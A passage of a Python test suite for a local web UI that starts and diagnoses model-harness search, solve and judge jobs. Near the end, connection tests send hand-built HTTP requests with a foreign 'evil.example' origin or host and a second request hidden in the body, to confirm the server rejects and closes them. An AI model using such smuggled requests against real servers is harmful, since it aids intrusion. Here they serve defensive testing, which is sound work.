        form = self.get("/api/config", path=source)[1]["form"]
        target = opened.with_name("copy.yaml")
        status, saved = self.post(
            "/api/config/save", path=str(target), form=form, rebase_from=str(source)
        )
        self.assertEqual((status, saved["saved"]), (200, True), saved)
        before = settings.resolve_paths(settings.load_yaml(source)[1], source)
        after = settings.resolve_paths(settings.load_yaml(target)[1], target)
        self.assertEqual(after, before)
        self.assertEqual(saved["context"]["paths"], before)
        written = settings.load_yaml(target)[1]
        for role, first in (
            ("proposer", source.parent / "tools" / "codex"),
            ("target2", source.parent / "bin" / "claude"),
            ("judge", source.parent / "tools" / "judge"),
        ):
            command = written[role]["command"]
            self.assertEqual(
                os.path.normpath(os.path.join(str(target.parent), command[0])), str(first)
            )
        self.assertEqual(written["proposer"]["command"][1:], ["exec"])
        self.assertEqual(written["storage"]["answers_dir"], "/absolute/answers")
        # Without the hint the values are written as they are, as before.
        plain = opened.with_name("plain.yaml")
        self.post("/api/config/save", path=str(plain), form=form)
        self.assertEqual(settings.load_yaml(plain)[1]["storage"]["memory_dir"], "memory")


class StartTests(ServerCase):
    """security#7, process-safety#7 and the two minor process findings: starting jobs safely."""

    def test_the_demo_gets_a_folder_of_its_own_and_stand_ins_for_every_model(self):
        import yaml

        self.swap(server, "ROOT", self.root)
        started = self.record_starts()
        status, job = self.post(
            "/api/job/start", kind="demo", rounds=2, batch=9, speed=0, workers=2
        )
        self.assertEqual(status, 200, job)
        config = Path(job["config"])
        base = config.parent
        self.assertEqual(base.parent, self.root / "runs" / "ui-demo")
        self.assertEqual(
            sorted(os.listdir(base / "jobs")), sorted(f"{name}.md" for name in server.DEMO_PROBLEMS)
        )
        self.assertEqual(os.listdir(base / "answers"), ["tree-edges.md"])
        self.assertTrue((base / "memory").is_dir() and (base / "papers").is_dir())
        values = yaml.safe_load(config.read_text(encoding="utf-8"))
        # The proposer is the Claude Code stand-in, with ultracode: the path the shipped workflow takes.
        self.assertEqual(
            {key: values["proposer"][key] for key in ("backend", "model", "effort", "ultracode")},
            {"backend": "claude", "model": "claude-opus-5-5", "effort": "max", "ultracode": True},
        )
        for role, script in (
            ("proposer", "fake_claude.py"),
            ("target", "fake_codex.py"),
            ("target2", "fake_claude.py"),
            ("judge", "fake_codex.py"),
        ):
            self.assertEqual(
                values[role]["command"], [sys.executable, "-B", str(UI / "demo" / script)]
            )
        self.assertEqual(
            (values["benchmark"], values["search"]["iterations"]),
            ({"path": "jobs", "batch_size": 0}, 2),
        )
        self.assertEqual(values["search"]["seed_harness"], str(self.root / "seeds" / "goal"))
        self.assertIs(values["search"]["sandbox"], os.name != "nt" and bool(shutil.which("codex")))
        self.assertEqual(
            started[0]["argv"][1:], ["-B", "run.py", "search", "--config", str(config)]
        )
        self.assertEqual(
            (started[0]["kind"], started[0]["env"]), ("demo", {"MH_DEMO_SPEED": "0.0"})
        )
        status, job = self.post("/api/job/start", kind="demo", batch=1)
        self.assertEqual(os.listdir(Path(job["config"]).parent / "jobs"), ["tournament-path.md"])

    def test_two_demos_in_one_second_get_two_folders(self):
        self.swap(server, "ROOT", self.root)
        self.swap(settings, "stamp", lambda: "2026-10-02_21-00-00")
        folders = [server.App._demo_folder() for _ in range(3)]
        self.assertEqual(len({str(folder) for folder in folders}), 3)
        self.assertTrue(
            all(
                folder.parent == self.root / "runs" / "ui-demo" and folder.is_dir()
                for folder in folders
            )
        )

    def test_a_second_environment_setup_is_refused_while_one_runs(self):
        self.swap(
            server, "ROOT", self.root
        )  # Whatever happens, the checkout's .venv is not touched.
        self.app.jobs.start(
            "setup",
            [sys.executable, "-c", "import time; time.sleep(120)"],
            title="Create .venv and install requirements",
            cwd=self.root,
        )
        started = self.record_starts()
        status, answer = self.post("/api/job/start", kind="setup")
        self.assertEqual(status, 409)
        self.assertIn("already being created", answer["error"])
        self.assertEqual(started, [])

    def test_one_search_per_memory_folder_however_the_folder_is_spelled(self):
        """A search runs on <root>/shared-memory. Other workflow files that name the same folder in another
        way are refused: first while run.py has not created the folder yet, then once it exists."""
        shared = self.root / "shared-memory"
        self.app.jobs.start(
            "search",
            [sys.executable, "-c", "import time; time.sleep(120)"],
            title="Search run-a",
            cwd=self.root,
            meta={"memory_dir": str(shared), "run_dir": str(self.root / "run-a")},
            key=self.app._memory_key(str(shared)),
        )
        (self.root / "CaSe-probe").mkdir()
        spellings = ["shared-memory", "./x/../shared-memory/"]
        if (self.root / "case-PROBE").exists():
            spellings.append("Shared-Memory")  # The same folder on a disk that ignores letter case.

        def start(spelling):
            text = WORKFLOW.replace("memory_dir: memory", f"memory_dir: {spelling}")
            path = write(
                self.root / f"b{len(spelling)}.yaml", text.replace("run_dir: run", "run_dir: b")
            )
            return self.post("/api/job/start", kind="search", config=str(path))

        for exists in (False, True):
            if exists:
                shared.mkdir()
                os.symlink(shared, self.root / "link-to-memory")
                spellings.append("link-to-memory")
            for spelling in spellings:
                with self.subTest(spelling=spelling, exists=exists):
                    status, answer = start(spelling)
                    self.assertEqual(status, 400, answer)
                    self.assertIn("'Search run-a' is still running", answer["error"])
                    self.assertIn("memory folder", answer["error"])
        self.assertEqual(len(self.app.jobs.running()), 1)
        started = (
            self.record_starts()
        )  # Another folder is free; the search itself is not started here.
        status, answer = start("another-memory")
        self.assertEqual((status, len(started)), (200, 1), answer)
        self.assertEqual(
            started[0]["key"], "memory:" + jobs.folder_key(str(self.root / "another-memory"))
        )

    def test_what_the_job_manager_refuses_is_passed_on_in_plain_words(self):
        def refuse(kind, argv, **options):
            raise ValueError(
                "'Search tcs' is still running and uses the same folders. Stop it first."
            )

        self.swap(self.app.jobs, "start", refuse)
        path = write(self.root / "w.yaml", WORKFLOW)
        status, answer = self.post("/api/job/start", kind="check", config=str(path))
        self.assertEqual(status, 400)
        self.assertEqual(
            answer["error"],
            "'Search tcs' is still running and uses the same folders. Stop it first.",
        )

        def unreadable(job_id):
            raise ValueError("The list of running processes could not be read. Try again.")

        for endpoint, name in (("/api/job/stop", "stop"), ("/api/job/kill-strays", "kill_strays")):
            self.swap(self.app.jobs, name, unreadable)
            self.assertEqual(
                self.post(endpoint, id="x"),
                (400, {"error": "The list of running processes could not be read. Try again."}),
            )


class ContinueTests(ServerCase):
    """The Continue dialog's choices reach run.py as flags: --stop-after N, --accept-runner-changes."""

    def test_the_pause_and_the_runner_change_become_run_py_flags(self):
        config = str(write(self.root / "w.yaml", WORKFLOW))
        started = self.record_starts()
        status, _ = self.post("/api/job/start", kind="search", config=config, stop_after=1)
        self.assertEqual(status, 200)
        self.assertEqual(started[-1]["argv"][-4:], ["--config", config, "--stop-after", "1"])
        self.assertEqual(started[-1]["title"], "Search run")
        # A Continue needs a run to continue, and a new search a folder without one (run.py's rules).
        status, answer = self.post("/api/job/start", kind="resume", config=config)
        self.assertEqual((status, answer["error"][:18]), (409, "Nothing to resume:"))
        run_dir = Path(self.app.context(config)["paths"]["run_dir"])
        write(run_dir / "run.json", "{}")
        status, answer = self.post("/api/job/start", kind="search", config=config)
        self.assertEqual(status, 409)
        self.assertIn("already holds a run", answer["error"])
        status, _ = self.post(
            "/api/job/start",
            kind="resume",
            config=config,
            stop_after="3",
            accept_runner_changes=True,
        )
        self.assertEqual(status, 200)
        self.assertEqual(
            started[-1]["argv"][-6:],
            ["--config", config, "--resume", "--stop-after", "3", "--accept-runner-changes"],
        )
        self.assertEqual(started[-1]["title"], "Continue run")
        # Without them, the commands are what they always were.
        self.post(
            "/api/job/start",
            kind="resume",
            config=config,
            stop_after="",
            accept_runner_changes=False,
        )
        self.assertEqual(started[-1]["argv"][-3:], ["--config", config, "--resume"])
        for body, words in (
            ({"kind": "resume", "stop_after": 0}, "1 or more"),
            ({"kind": "resume", "stop_after": "two"}, "whole number"),
            ({"kind": "resume", "stop_after": 1.5}, "whole number"),
            ({"kind": "resume", "stop_after": True}, "whole number"),
            ({"kind": "resume", "stop_after": [1]}, "whole number"),
            ({"kind": "resume", "stop_after": {"n": 1}}, "whole number"),
            ({"kind": "resume", "accept_runner_changes": "true"}, "true or false"),
            ({"kind": "resume", "accept_runner_changes": 1}, "true or false"),
            (
                {"kind": "search", "accept_runner_changes": True},
                "only be accepted when a run is continued",
            ),
        ):
            with self.subTest(body=body):
                status, answer = self.request(
                    "POST", "/api/job/start", body=dict(body, config=config)
                )
                self.assertEqual(status, 400, answer)
                self.assertIn(words, answer["error"])
        self.assertEqual(len(started), 3)

    def test_new_problems_become_a_run_py_flag(self):
        config = str(write(self.root / "w.yaml", WORKFLOW))
        started = self.record_starts()
        run_dir = Path(self.app.context(config)["paths"]["run_dir"])
        write(run_dir / "run.json", "{}")

        def start(**body):
            return self.post("/api/job/start", kind="resume", config=config, **body)

        self.assertEqual(start(accept_new_problems=True)[0], 200)
        self.assertEqual(
            started[-1]["argv"][-4:], ["--config", config, "--resume", "--accept-new-problems"]
        )
        # With a pause and the runner change too, in the order run.py's own hint names them.
        status, _ = start(stop_after=2, accept_runner_changes=True, accept_new_problems=True)
        self.assertEqual(status, 200)
        self.assertEqual(
            started[-1]["argv"][2:],
            [
                "run.py", "search", "--config", config, "--resume", "--stop-after", "2",
                "--accept-runner-changes", "--accept-new-problems",
            ],
        )  # fmt: skip
        self.assertEqual(started[-1]["title"], "Continue run")
        start(accept_new_problems=False)
        self.assertEqual(started[-1]["argv"][-3:], ["--config", config, "--resume"])
        musts = "'accept_new_problems' must be true or false."
        for body, words in (
            ({"kind": "resume", "accept_new_problems": "true"}, musts),
            ({"kind": "resume", "accept_new_problems": 1}, musts),
            ({"kind": "resume", "accept_new_problems": [True]}, "true or false"),
            ({"kind": "search", "accept_new_problems": "yes"}, "true or false"),
            (
                {"kind": "search", "accept_new_problems": True},
                "only be accepted when a run is continued",
            ),
        ):
            with self.subTest(body=body):
                body = dict(body, config=config)
                status, answer = self.request("POST", "/api/job/start", body=body)
                self.assertEqual(status, 400, answer)
                self.assertIn(words, answer["error"])
        self.assertEqual(len(started), 3)

    def test_the_local_workflow_is_selected_over_a_shipped_template(self):
        workflows = self.root / "workflows"
        template = write(workflows / "workflow.yaml", WORKFLOW)
        self.swap(settings, "WORKFLOWS", workflows)
        self.app.prefs.set("last_config", str(template))
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(template))
        local = write(workflows / "workflow.local.yaml", WORKFLOW)
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(local.resolve()))
        # A file of the user's own, chosen last time, stays selected.
        mine = write(self.root / "mine.yaml", WORKFLOW)
        self.app.prefs.set("last_config", str(mine))
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(mine))
        self.app.prefs.set("last_config", None)
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(local.resolve()))
        # A template asked for in this session (web_ui --config, or picked in the page) stays selected.
        self.app.prefs.set("last_config", str(template))
        self.app.explicit_config = str(template)
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(template))
        self.app.explicit_config = None
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(local.resolve()))
        # The page restoring its selection is no choice; a pick is.
        self.get("/api/config", path=str(template))
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(local.resolve()))
        self.get("/api/config", path=str(template), pick="1")
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(template))


class SolveTests(ServerCase):
    """Solve one and Judge this proof: `run.py solve` and `run.py judge` started from the page."""

    def demo(self):
        """The offline demo's workflow (stand-ins for every model) in this test's folder."""
        self.app.prefs.set("demo_speed", 0)
        return str(server.App._write_demo(self.root / "demo", sys.executable, rounds=1, problems=2))

    def finished(self, job_id, seconds=120):
        deadline = time.time() + seconds
        while time.time() < deadline:
            job = self.app.jobs.get(job_id)
            if job["status"] not in ("running", "stopping"):
                return job
            time.sleep(0.1)
        self.fail(f"job {job_id} is still running")

    def test_a_harness_is_copied_without_scratch_or_other_files(self):
        source = self.root / "harness"
        write(source / "harness.py", "def solve(problem, llm):\n    return llm(problem)\n")
        write(source / "prompts" / "critic.md", "be strict")
        write(source / "manifest.json", "{}")
        write(source / ".work" / "episode-1" / "notes.md", "scratch")
        write(source / "__pycache__" / "x.txt", "cache")
        copied = server.App._copy_harness(str(source), self.root / "copy")
        self.assertEqual(copied, ["harness.py", os.path.join("prompts", "critic.md")])
        self.assertEqual(sorted(os.listdir(self.root / "copy")), ["harness.py", "prompts"])

    def test_what_a_solve_is_asked_for_must_exist(self):
        config = self.demo()
        started = self.record_starts()
        seed = {"kind": "seed"}
        for harness, problem, words in (
            (seed, {"kind": "benchmark", "id": "missing"}, "no usable problem"),
            (seed, {"kind": "text", "text": "  "}, "Enter a problem statement"),
            (
                {"kind": "path", "path": str(self.root)},
                {"kind": "text", "text": "x"},
                "No harness.py",
            ),
            ({"kind": "memory", "name": "../x"}, {"kind": "text", "text": "x"}, "Choose a harness"),
        ):
            with self.subTest(words=words):
                status, answer = self.post(
                    "/api/job/start", kind="solve", config=config, harness=harness, problem=problem
                )
                self.assertEqual(status, 400, answer)
                self.assertIn(words, answer["error"])
        self.assertEqual(started, [])
        status, answer = self.post(
            "/api/job/start", kind="judge", config=config, solve_dir=str(self.root)
        )
        self.assertEqual(status, 403, answer)

    @needs_runner
    def test_the_seed_solves_a_problem_and_the_judge_scores_the_proof(self):
        """The real run.py solve and run.py judge, with the demo's stand-ins as the models (and the real
        `codex sandbox` when codex is on PATH): nothing calls a model."""
        config = self.demo()
        status, job = self.post(
            "/api/job/start",
            kind="solve",
            config=config,
            harness={"kind": "seed"},
            problem={"kind": "benchmark", "id": "tournament-path"},
        )
        self.assertEqual(status, 200, job)
        done = self.finished(job["id"])
        self.assertEqual(done["status"], "finished", self.app.jobs.tail(job["id"])["text"])
        solve = self.get("/api/solves")[1]["solves"][0]
        result = solve["result"]
        # One goal session: the seed asks once, and the app-server stand-in plays its turns.
        self.assertEqual(
            (solve["info"]["problem"], result["status"], result["calls"]),
            ("tournament-path", "ok", 1),
        )
        self.assertEqual(set(result["usage"]), {"gpt-6.1-sol", "claude-opus-5-5"})
        self.assertEqual(solve["log"], "")
        self.assertTrue((Path(solve["dir"]) / "out" / "call-001" / "goal.json").is_file())
        self.assertIn("Demo quality: 2", solve["proof"])
        self.assertIn("tournament", solve["problem"])
        status, job = self.post(
            "/api/job/start", kind="judge", config=config, solve_dir=solve["dir"]
        )
        self.assertEqual(status, 200, job)
        self.assertEqual(self.finished(job["id"])["status"], "finished")
        judged = self.get("/api/solves")[1]["solves"][0]["judges"]
        self.assertEqual(len(judged), 1)
        self.assertEqual(
            (judged[0]["result"]["category"], judged[0]["result"]["score"], judged[0]["finished"]),
            ("PASS", 1, True),
        )
        self.assertGreater(judged[0]["seconds"], 0)


class DeadlineTests(ServerCase):
    """When a running harness run reaches its whole-problem time limit, for the weekly-limit
    warning: the limit is on active time, which run.py's state.json keeps."""

    def episode(self, name, limit=1000, state=None, result=None, launched=5000):
        folder = self.root / name
        write_json(folder / "launch.json", {"limits": {"problem_timeout_seconds": limit}})
        os.utime(folder / "launch.json", (launched, launched))
        if state is not None:
            write_json(folder / "state.json", state)
            os.utime(folder / "state.json", (launched + 700, launched + 700))
        if result is not None:
            write_json(folder / "result.json", result)
        return str(folder)

    def deadlines(self, *folders):
        episodes = {
            folder: ledger.read_object(os.path.join(folder, "launch.json")) for folder in folders
        }
        return server.App.deadlines([], episodes)

    def test_a_run_without_state_counts_from_its_start(self):
        self.assertEqual(self.deadlines(self.episode("a")), [6000])

    def test_a_run_with_state_has_what_is_left_of_its_active_time_from_the_last_write(self):
        running = self.episode("a", state={"status": "running", "active_seconds": 250.0})
        # The state was written 700 s after the launch with 250 s of active time: 750 s are left.
        self.assertEqual(self.deadlines(running), [5700 + 750])
        spent = self.episode("b", state={"status": "running", "active_seconds": 5000})
        self.assertEqual(self.deadlines(spent), [5700])

    def test_a_run_that_is_paused_or_over_has_no_deadline_and_no_limit_means_none(self):
        folders = [
            self.episode("p", state={"status": "paused", "active_seconds": 1}),
            self.episode("d", state={"status": "done", "active_seconds": 1}),
            self.episode("l", state={"status": "limit", "active_seconds": 1}),
            self.episode("r", result={"status": "ok"}),
            self.episode("n", limit=0),
        ]
        self.assertEqual(self.deadlines(*folders), [])
        # A state.json that is not a record is not trusted: the launch time counts.
        odd = self.episode("o", state={"status": "running", "active_seconds": "soon"})
        self.assertEqual(self.deadlines(odd), [6000])


class DiagnosisTests(ServerCase):
    """runner-fidelity#6: every refusal run.py can give on resume has an explanation."""

    def diagnose(self, console, context=None, **job):
        folder = self.root / "state" / "jobs" / "job-1"
        write(folder / "console.log", "$ python -B run.py search --resume\n" + console + "\n")
        job = dict(
            {
                "id": "job-1",
                "kind": "resume",
                "exit_code": 1,
                "argv": ["/opt/runner/bin/python", "-B", "run.py"],
            },
            **job,
        )
        return self.app.diagnose(job, context)

    def test_resume_refusals_are_explained(self):
        cases = {
            "Error: Candidate source or prompts changed since frozen: /m/harness1": "already frozen",
            "Error: Candidate source changed since it was frozen": "already frozen",
            "Error: Selected candidate changed since evaluation": "already frozen",
            "Error: Exported harness or prompts changed": "best/",
            "Error: Harness origin does not match this run/round": "belongs to another run",
            "Error: Resume requires unchanged configuration, problem set, answers, seed harness, "
            "judge, and runner/prompts": "Validate",
            "Error: The seed harness changed since this run started; start a new run": "seed harness",
        }
        for console, expected in cases.items():
            with self.subTest(console=console):
                found = self.diagnose(console)
                self.assertEqual(found["summary"], console)
                self.assertEqual(len(found["hints"]), 1, found)
                self.assertIn(expected, found["hints"][0])

    def test_pause_lock_and_refusal_failures_are_explained(self):
        """The failures that came with pausing and continuing, the run lock, retries and refusals."""
        cases = {
            "Error: Resume requires unchanged runner code: runner code: run.py was changed. Undo the "
            "change or start a new run (a new search.run_dir). To continue with the new runner code "
            "anyway, add --accept-runner-changes (earlier rounds were evaluated with the old code).": (
                "accept",
                2,
            ),
            "Error: Another search is running in /r/run (it holds /r/run/.lock); wait for it to end "
            "or stop it first": ("Wait for it to end", 1),
            "Error: Target failed; resume to retry. call-007 failed: InfrastructureError: Codex did "
            "not complete successfully (the provider refused the request: The 'gpt-6.1-sol' model is "
            "not supported when using Codex with a ChatGPT account.)": ("choose another model", 4),
            "Error: Proposal failed (unscored); resume to retry. See /m/harness2/proposal-001: "
            "InfrastructureError: Claude Code did not complete successfully (the provider refused the "
            "request: API Error: 400 Claude Code 2.1.269 does not support this model; version 2.1.280 or "
            "newer is required. Run 'claude update')": ("claude update", 4),
        }
        for console, (expected, count) in cases.items():
            with self.subTest(console=console[:60]):
                hints = self.diagnose(console)["hints"]
                self.assertIn(expected.lower(), " ".join(hints).lower())
                self.assertEqual(len(hints), min(count, 3), hints)
        # The provider's words lead: the specific advice comes before the general one.
        hints = self.diagnose(list(cases)[2])["hints"]
        self.assertIn("Choose another model in Settings", hints[0])

    def test_added_problem_failures_are_explained(self):
        """The messages run.py gives about problems added to a started run, on resume and in
        add-problems."""
        refused = (
            "Error: Resume requires unchanged {}: problem set: c was added. Undo the change or "
            "start a new run (a new search.run_dir). To continue with the problems added since "
            "the run started (c), add {}: round 1 evaluates them too."
        )
        offers = "Continue on the Overview offers to include them"
        both = "--accept-runner-changes and --accept-new-problems"
        cases = {
            refused.format("problem set", "--accept-new-problems"): ((offers, 2),),
            refused.format("problem set, runner code", both): ((offers, 3), ("accept", 3)),
            "Error: add-problems is running in /r/run (it holds /r/run/.added.lock): a search "
            "cannot start until it ends; it saves what it finished and can be started again": (
                ("Stop button", 1),
            ),
            "Error: add-problems is already running in /r/run (it holds /r/run/.added.lock); it "
            "saves what it finished and can be started again once it has ended": (
                ("already working", 1),
            ),
            "Error: Problems can be added only before round 2 starts (its candidate was written "
            "for the problem set of round 1): c would need a new run (a new search.run_dir).": (
                ("Round 2 already exists", 1),
            ),
            "Error: No run to add problems to: /r/run/run.json does not exist": (
                ("no run in this run folder", 1),
            ),
            "Error: The run has not started round 1: nothing to add to; the run evaluates every "
            "problem of the folder when it gets there": (("Round 1 has no harness", 1),),
            "Error: add-problems needs benchmark.batch_size: 0 (the whole set every round): with "
            "a random sample, added problems simply enter the later rounds' draws": (
                ("random sample", 1),
            ),
            "Error: The run's settings, judge or seed changed since it started, so evaluations "
            "made now would not be comparable with its own: settings: limits.max_calls: 0 -> 7": (
                ("not be comparable", 1),
            ),
            "Error: No problem was added to the problem folder since the run started": (
                ("holds no problem", 1),
            ),
        }
        for console, expected in cases.items():
            with self.subTest(console=console[:70]):
                hints = self.diagnose(console, kind="add_problems")["hints"]
                for words, count in expected:
                    self.assertTrue(any(words in hint for hint in hints), (words, hints))
                    self.assertEqual(len(hints), count, hints)
        # The refusal of a resume that run.py gave before this change keeps saying what it said.
        changed = "Error: Resume requires unchanged problem set: problem set: a.md was changed"
        (hint,) = self.diagnose(changed)["hints"]
        self.assertIn("Problems added to the problem folder since the run started can be", hint)
        self.assertIn("an edited or removed problem cannot", hint)

    def test_a_force_stopped_search_says_what_was_lost_and_what_is_kept(self):
        console = "Interrupted. Completed evaluations are preserved; search supports --resume."
        paused = self.diagnose(console, stop_requested=True, exit_code=0)
        self.assertEqual(paused["hints"], [server.STOPPED])
        forced = self.diagnose(console, stop_requested=True, forced=True, exit_code=-9)
        self.assertEqual(forced["summary"], "Stopped on request.")
        self.assertEqual(forced["hints"], [server.STOPPED, jobs.FORCED])
        self.assertIn("whatever the run had not saved is lost", jobs.FORCED)
        self.assertIn("Continue resumes from the last saved state", jobs.FORCED)

    def test_a_stopped_evaluation_of_added_problems_says_what_stop_kept(self):
        console = "Interrupted. Completed evaluations are preserved; search supports --resume."
        found = self.diagnose(console, kind="add_problems", stop_requested=True)
        self.assertEqual(found["summary"], "Stopped on request.")
        self.assertIn("start it again", found["hints"][0])
        self.assertIn("search is not affected", found["hints"][0])
        self.assertNotIn("Resume (Continue)", found["hints"][0])
        # Ended from outside, no error printed: the same words, not the search's.
        found = self.diagnose("", kind="add_problems", exit_code=-15)
        self.assertIn("start it again", found["hints"][0])
        # The same console of a search keeps its own explanation.
        self.assertIn("Resume (Continue)", self.diagnose(console)["hints"][0])

    def test_problem_set_failures_point_to_the_problems_page(self):
        for console in (
            "Error: Set benchmark.path in your workflow YAML before running",
            (
                "Error: No problems found in /r/jobs: add one file per problem (.md, .txt, .tex or "
                "no extension; the file name without its extension is the id)"
            ),
            (
                "Error: Problem file is not UTF-8 text: p1 (byte 3); a problem file must hold the "
                "statement as plain text (Markdown or LaTeX)"
            ),
            (
                "Error: Problem file is not text (it contains NUL bytes): p1; a problem file must "
                "hold the statement as plain text (Markdown or LaTeX)"
            ),
            "Error: Problem set not found: /r/jobs",
            "Error: Links are not supported in the problem folder: /r/jobs/p1.md",
            "Error: Two problem files have the id 'p1': p1.md and p1.txt",
            "Error: Empty problem statement: p1 (p1.md)",
            "Error: Problem IDs collide on a case-insensitive filesystem: P1",
        ):
            with self.subTest(console=console):
                hints = self.diagnose(console, kind="check")["hints"]
                self.assertEqual(len(hints), 1, hints)
                self.assertIn("Problems page", hints[0])

    @needs_runner
    def test_the_problem_set_markers_are_run_py_s_own_words(self):
        empty = self.root / "jobs"
        empty.mkdir()
        for path in (empty, self.root / "missing", ""):
            benchmark = {
                "path": str(path),
                "id_column": "id",
                "problem_column": "p",
                "batch_size": 0,
            }
            with self.subTest(path=path), self.assertRaises(ValueError) as raised:
                run.load_problems(benchmark)
            hints = self.diagnose(f"Error: {raised.exception}", kind="check")["hints"]
            self.assertTrue(hints and "Problems page" in hints[0], hints)

    def test_no_hint_speaks_of_the_old_judge_or_the_paper_snapshot(self):
        for marker, hint in server.HINTS:
            for word in ("pydantic", "judge.python:", "Judge Python", "snapshot", "0.5"):
                self.assertNotIn(word, hint, marker)

    def test_the_hints_call_a_base_model_a_base_model(self):
        for marker, hint in server.HINTS:
            self.assertNotIn("student", hint.lower(), marker)
        said = {
            "target2.model must differ": "The two base models need different model names",
            "Executable not found": "(proposer, base model or judge)",
            "the provider refused the request": "a base model call is not retried",
            "Target failed": "A base model call failed for good",
        }
        for marker, words in said.items():
            hint = next(hint for found, hint in server.HINTS if found == marker)
            self.assertIn(words, hint, marker)

    def test_import_errors_name_the_python_that_failed(self):
        hints = self.diagnose("ModuleNotFoundError: No module named 'yaml'")["hints"]
        self.assertEqual(len(hints), 1)
        self.assertIn("The Python that runs run.py (/opt/runner/bin/python)", hints[0])
        self.assertIn("(yaml)", hints[0])
        self.assertIn("Open System", hints[0])

    def test_a_stopped_job_needs_no_guessing(self):
        found = self.diagnose("Error: Judge failed; resume to retry", stop_requested=True)
        self.assertEqual(found["hints"], [server.STOPPED])

    def test_a_job_that_printed_no_error_is_described_by_how_it_ended(self):
        """The last line of the console is not a reason; a process killed from outside prints none."""
        console = "Candidate 1/2\n  challenger problem 2/2: demo-bfs"
        killed = self.diagnose(console, exit_code=-9)
        self.assertIn("SIGKILL", killed["summary"])
        self.assertIn(
            "The last line it printed: challenger problem 2/2: demo-bfs", killed["summary"]
        )
        self.assertEqual(killed["hints"], [server.STOPPED])
        unknown = self.diagnose(console, exit_code=None)
        self.assertIn("not recorded", unknown["summary"])
        self.assertEqual(unknown["hints"], [])
        self.assertIn("exited with code 3", self.diagnose(console, exit_code=3)["summary"])
        self.assertEqual(
            self.diagnose("Error: Judge failed; resume to retry", exit_code=1)["summary"][:19],
            "Error: Judge failed",
        )


class ConnectionTests(ServerCase):
    """security#5 and compat-robustness#7: rejected requests, unexpected errors and dropped connections."""

    def statuses(self, answer):
        return [
            line.split(b" ", 2)[1] for line in answer.split(b"\r\n") if line.startswith(b"HTTP/1.")
        ]

    def smuggle(self, head, inner=None):
        inner = (
            inner or f"GET /static/api.js HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\n\r\n".encode()
        )
        head = head.replace("LENGTH", str(len(inner))).replace("HOST", f"127.0.0.1:{self.port}")
        return self.raw(head.encode() + inner)

    def test_a_rejected_request_cannot_carry_a_second_one_in_its_body(self):
        cases = {
            "foreign origin": ("POST /api/export HTTP/1.1\r\nHost: HOST\r\nOrigin: http://evil.example\r\nContent-Type: text/plain\r\nContent-Length: LENGTH\r\n\r\n", b"403"),
            "foreign host": ("GET /api/bootstrap HTTP/1.1\r\nHost: evil.example\r\nContent-Length: LENGTH\r\n\r\n", b"403"),
            "not json": ("POST /api/export HTTP/1.1\r\nHost: HOST\r\nContent-Type: text/plain\r\nContent-Length: LENGTH\r\n\r\n", b"415"),
            "no token, GET with a body": ("GET /api/bootstrap HTTP/1.1\r\nHost: HOST\r\nContent-Length: LENGTH\r\n\r\n", b"401"),
            "no length": ("POST /api/export HTTP/1.1\r\nHost: HOST\r\nContent-Type: application/json\r\nTransfer-Encoding: chunked\r\n\r\n", b"411"),
            "too large": ("POST /api/export HTTP/1.1\r\nHost: HOST\r\nContent-Type: application/json\r\nContent-Length: 99999999\r\n\r\n", b"413"),
            "unknown endpoint, GET with a body": ("GET /api/nothing HTTP/1.1\r\nHost: HOST\r\nContent-Length: LENGTH\r\n\r\n", b"404"),
            "static file, GET with a body": ("GET /static/api.js HTTP/1.1\r\nHost: HOST\r\nContent-Length: LENGTH\r\n\r\n", b"200"),
        }  # fmt: skip
        for name, (head, expected) in cases.items():
            with self.subTest(case=name):
                answer, closed = self.smuggle(head)
                self.assertEqual(self.statuses(answer), [expected])
                self.assertIn(b"\r\nConnection: close\r\n", answer)
                self.assertTrue(closed, "the server kept the connection open")

    def test_a_rejected_request_with_a_large_body_still_gets_its_answer(self):
        """A connection closed with unread data is reset, and the reset can overtake the answer."""
        for _ in range(10):
            status, answer = self.request(
                "POST", "/api/export", body="x" * 600_000, headers={"Content-Type": "text/plain"}
            )
            self.assertEqual((status, answer), (415, {"error": "Requests must be JSON."}))

    def test_a_request_without_the_token_ends_its_connection(self):
        body = b'{"format": "csv"}'
        inner = (
            f"POST /api/export HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\nContent-Type: application/json\r\nContent-Length: {len(body)}\r\n\r\n".encode()
            + body
        )
        answer, closed = self.raw(inner + inner)
        self.assertEqual((self.statuses(answer), closed), ([b"401"], True))

    def test_an_accepted_connection_is_still_reused(self):
        connection = http.client.HTTPConnection("127.0.0.1", self.port, timeout=30)
        self.addCleanup(connection.close)
        headers = {"X-MH-Token": self.token, "Content-Type": "application/json"}
        body = json.dumps({"config": str(write(self.root / "w.yaml", WORKFLOW)), "format": "csv"})
        for _ in range(3):
            connection.request("POST", "/api/export", body=body, headers=headers)
            response = connection.getresponse()
            self.assertEqual((response.status, json.loads(response.read())["calls"]), (200, 0))
            self.assertIsNone(response.getheader("Connection"))
            connection.request("GET", "/api/configs", headers=headers)
            response = connection.getresponse()
            self.assertEqual(response.status, 200)
            response.read()
        self.assertIsNotNone(
            connection.sock, "the server closed a connection it had no reason to close"
        )

    def test_an_unexpected_error_is_one_json_answer_and_one_line_in_the_terminal(self):
        def broken(app, query):
            return {}.missing  # An AttributeError, as a damaged file can cause deep inside a scan.

        self.swap(server, "GET_ROUTES", dict(server.GET_ROUTES, **{"/api/configs": broken}))
        terminal = io.StringIO()
        with contextlib.redirect_stderr(terminal):
            answers = [self.get("/api/configs") for _ in range(4)]
        for status, answer in answers:
            self.assertEqual(status, 500)
            self.assertIn("AttributeError", answer["error"])
            self.assertLess(len(answer["error"]), 400)
        printed = terminal.getvalue()
        self.assertEqual(len(printed.splitlines()), 1, printed)
        self.assertIn("GET /api/configs", printed)
        self.assertIn("AttributeError", printed)
        self.assertNotIn("Traceback", printed)
        self.assertEqual(self.get("/api/bootstrap")[0], 200)

    def test_text_that_utf8_cannot_hold_still_reaches_the_page(self):
        """Half of a surrogate pair (a CLI can cut a string inside an emoji) must not cost the whole answer."""
        self.swap(
            server,
            "GET_ROUTES",
